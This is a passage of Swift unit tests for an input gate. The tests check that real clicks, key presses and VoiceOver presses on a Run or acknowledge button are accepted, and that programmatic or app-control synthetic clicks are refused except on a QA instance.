    func testAnAccessibilityPressOnTheRunItAsShownTickTicksItWhenVoiceOverIsOn() throws {
        let p = try makePressable(.tick, voiceOver: true)
        pressThroughAccessibility(p.button)
        assertAccepted(p, "an Accessibility press with VoiceOver on")
        XCTAssertEqual(p.sheet.sheet.acknowledgeButton.state, .on)
        XCTAssertTrue(p.sheet.sheet.runButton.isEnabled, "Run is offered once ticked")
    }

    func testAnAccessibilityPressWithVoiceOverOnWorksWhenOnlyAnOldEventIsCurrentToo() throws {
        // Not only under a recent click: whatever the app last handled, VoiceOver's press is accepted.
        for control in PersonControl.allCases {
            let p = try makePressable(control, voiceOver: true)
            makeCurrent(RunEvents.stale(in: p.sheet.window))
            _ = p.button.accessibilityPerformPress()
            assertAccepted(p, "an Accessibility press with VoiceOver on and only an old event current")
        }
    }

    // A person's click on the real button

    func testAPersonsClickOnEachButtonStillDoesItsJobWithVoiceOverOff() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control)
            personClicks(p.button)
            assertAccepted(p, "a person's click")
        }
    }

    func testAPersonsClickOnEachButtonStillDoesItsJobWithVoiceOverOn() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control, voiceOver: true)
            personClicks(p.button)
            assertAccepted(p, "a person's click with VoiceOver on")
        }
    }

    func testAPersonsSlowClickOnRunStillRunsWhenTheMouseWasHeldDownForOverASecond() throws {
        // The action fires on the mouse-up. The mouse-down is older than the gate's age limit, the mouse-up
        // (what the tracking loop last read, so what is current) is fresh: a held click is still a click.
        let p = try makePressable(.run)
        let down = GestureFixtures.mouse(.leftMouseDown, in: p.sheet.window,
                                         timestamp: ProcessInfo.processInfo.systemUptime - 5)
        makeCurrent(RunEvents.human(in: p.sheet.window))

        p.button.whileHandling(down) { p.button.performClick(nil) }

        assertAccepted(p, "a click held for five seconds")
    }

    func testAPersonsKeyPressOnTheFocusedButtonStillDoesItsJob() throws {
        // Space on a focused button reaches the button as a key event: the action fires under it.
        let p = try makePressable(.run)
        let key = RunEvents.humanKey(in: p.sheet.window, characters: " ", keyCode: 49)

        p.button.whileHandling(key) { p.button.performClick(nil) }

        assertAccepted(p, "a key press on the button")
    }

    // Code calling performClick is not a person's click, whatever event is current

    func testProgrammaticClickOnEachButtonDoesNothingEvenWhenAFreshPersonsEventIsCurrent() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control)
            programmaticClick(p.button, whileCurrentIs: RunEvents.human(in: p.sheet.window))
            assertRefused(p, "performClick from code under a fresh click")
        }
    }

    func testProgrammaticClickOnEachButtonDoesNothingWhenAnOldPersonsEventIsCurrent() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control)
            programmaticClick(p.button, whileCurrentIs: RunEvents.stale(in: p.sheet.window))
            assertRefused(p, "performClick from code under an old click")
        }
    }

    func testProgrammaticClickOnRunDoesNothingWhenAFreshKeyPressIsCurrent() throws {
        let p = try makePressable(.run)
        programmaticClick(p.button, whileCurrentIs: RunEvents.humanKey(in: p.sheet.window))
        assertRefused(p, "performClick from code under a fresh key press")
    }

    // What app-control does

    func testAnAppControlClickOnEachButtonDoesNothingEvenWithVoiceOverOn() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control, voiceOver: true)
            let event = try RunEvents.appControl(in: p.sheet.window)

            p.button.whileHandling(event) { p.button.performClick(nil) }

            assertRefused(p, "an app-control event")
        }
    }

    func testAnAppControlKeyPressOnEachButtonDoesNothingEvenWithVoiceOverOn() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control, voiceOver: true)
            let event = RunEvents.key(in: p.sheet.window, keyCode: 49, characters: " ", appControl: true)
            XCTAssertTrue(SyntheticInputGate.isSynthetic(event), "harness: app-control stamped it")

            p.button.whileHandling(event) { p.button.performClick(nil) }

            assertRefused(p, "an app-control key press")
        }
    }

    func testAnAccessibilityPressWhileAppControlRunsARequestDoesNothingEvenWithVoiceOverOn() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control, voiceOver: true)
            SyntheticInputGate.begin()
            defer { SyntheticInputGate.end() }

            pressThroughAccessibility(p.button)

            assertRefused(p, "an Accessibility press during an app-control request, VoiceOver on")
        }
    }

    func testAClickThatLooksHumanWhileAppControlRunsARequestDoesNothing() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control)
            SyntheticInputGate.begin()
            defer { SyntheticInputGate.end() }

            personClicks(p.button)

            assertRefused(p, "a human-looking click during an app-control request")
        }
    }

    func testTheQAInstanceLetsAnAppControlClickOnEachButtonThrough() throws {
        for control in PersonControl.allCases {
            let p = try makePressable(control, allowsSynthetic: true)
            let event = try RunEvents.appControl(in: p.sheet.window)

            p.button.whileHandling(event) { p.button.performClick(nil) }

            assertAccepted(p, "an app-control click on the QA instance")
        }
    }

}
